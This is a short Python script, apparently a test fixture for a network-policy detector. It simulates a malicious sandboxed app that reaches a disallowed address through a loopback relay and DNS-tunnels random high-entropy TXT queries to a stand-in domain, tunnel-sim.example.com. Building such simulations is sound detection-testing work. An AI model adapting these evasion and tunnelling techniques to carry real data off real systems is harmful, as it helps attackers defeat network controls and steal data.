# MALICIOUS caged app: (1) pivots through an UNCAGED loopback relay (127.0.0.1:5433) that dials 1.1.1.1:443, which
# this workload's policy does not allow; (2) DNS-tunnels high-entropy TXT queries through the allowed resolver.
import sys, time, socket, threading, random
sys.path.insert(0, "/opt/dettest")
from dnsq import query
def relay_client():
    while True:
        try:
            s = socket.create_connection(("127.0.0.1", 5433), timeout=3); s.sendall(b"GET / HTTP/1.0\r\n\r\n"); time.sleep(2); s.close()
        except Exception as e:
            print("relay client", e, flush=True)
        time.sleep(3)
def tunnel():
    alpha = "abcdefghijklmnopqrstuvwxyz234567"
    while True:
        t0 = time.time()
        for i in range(300):
            lab = lambda k: "".join(random.choice(alpha) for _ in range(k))
            query(lab(40) + "." + lab(20) + ".t.tunnel-sim.example.com", "TXT", timeout=0.05)
            time.sleep(max(0, t0 + (i + 1) * 60 / 300 - time.time()))
        time.sleep(60)
threading.Thread(target=relay_client, daemon=True).start()
threading.Thread(target=tunnel, daemon=True).start()
while True:
    time.sleep(60); print("app5 alive", flush=True)
